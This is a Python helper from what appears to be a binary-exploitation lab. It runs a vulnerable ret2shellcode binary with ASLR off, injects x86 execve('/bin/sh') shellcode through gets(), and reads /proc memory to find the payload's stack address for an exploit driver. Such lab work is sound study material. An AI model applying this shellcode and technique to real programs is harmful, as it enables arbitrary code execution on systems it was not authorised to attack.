#!/usr/bin/env python3
"""Measure the actual stack address of the ret2shellcode payload.

Why this is needed:
    The course slide says buf2 is rwx, but on this kernel the .bss page is
    rw-p (see logs/2026-12-10-02-gdb-inspect.log). The stack is rwxp, so the
    adapted exploit puts the shellcode on the stack. With ASLR disabled for
    the process (setarch -R), the stack address is deterministic, but it
    depends on argv/env. This helper launches the target with exactly the
    same argv/env as the exploit driver, pauses gets() after 108 bytes (no
    newline), and scans /proc/<pid>/mem for the shellcode.

This is a local measurement tool for the lab environment, not a remote
exploit primitive. The exploit driver uses the measured address.
"""

from __future__ import annotations

import argparse
import os
import re
import subprocess
import time
from pathlib import Path

SHELLCODE = bytes.fromhex(
    "31c050682f2f7368682f62696e89e3505389e131d2b00bcd80"
)
OFFSET_TO_EBP = 108


def measure_once(task_dir: Path, binary: Path, timeout: float = 3.0) -> int:
    env = {"PWD": str(task_dir), "SHLVL": "0"}
    proc = subprocess.Popen(
        ["setarch", "i386", "-R", str(binary)],
        cwd=str(task_dir),
        env=env,
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
    )
    try:
        assert proc.stdin is not None
        # Write 108 bytes without a newline: gets() blocks waiting for the
        # rest of the line, so the process stays alive while we inspect it.
        proc.stdin.write(SHELLCODE + b"A" * (OFFSET_TO_EBP - len(SHELLCODE)))
        proc.stdin.flush()

        deadline = time.time() + timeout
        while time.time() < deadline:
            maps = Path(f"/proc/{proc.pid}/maps").read_text()
            m = re.search(r"^([0-9a-f]+)-([0-9a-f]+) rwxp .*\[stack\]$", maps, re.M)
            if not m:
                time.sleep(0.05)
                continue
            start, end = int(m.group(1), 16), int(m.group(2), 16)
            try:
                with open(f"/proc/{proc.pid}/mem", "rb", 0) as mem:
                    mem.seek(start)
                    data = mem.read(end - start)
            except OSError:
                time.sleep(0.05)
                continue
            idx = data.find(SHELLCODE)
            if idx >= 0:
                return start + idx
            time.sleep(0.05)
        raise RuntimeError("shellcode not found on the stack")
    finally:
        proc.kill()
        proc.wait()


def main() -> int:
    task_dir = Path(__file__).resolve().parent.parent
    parser = argparse.ArgumentParser(description="measure ret2shellcode stack address")
    parser.add_argument("--binary", default=str(task_dir / "work" / "ret2shellcode"))
    parser.add_argument("--reps", type=int, default=3)
    args = parser.parse_args()

    addrs = []
    for i in range(args.reps):
        addr = measure_once(task_dir, Path(args.binary))
        addrs.append(addr)
        print(f"[+] run {i + 1}: STACK_ADDR=0x{addr:08x}")
    print(f"[+] stable: {'yes' if len(set(addrs)) == 1 else 'no'}")
    print(f"[+] shellcode: {len(SHELLCODE)} bytes")
    return 0 if len(set(addrs)) == 1 else 1


if __name__ == "__main__":
    raise SystemExit(main())
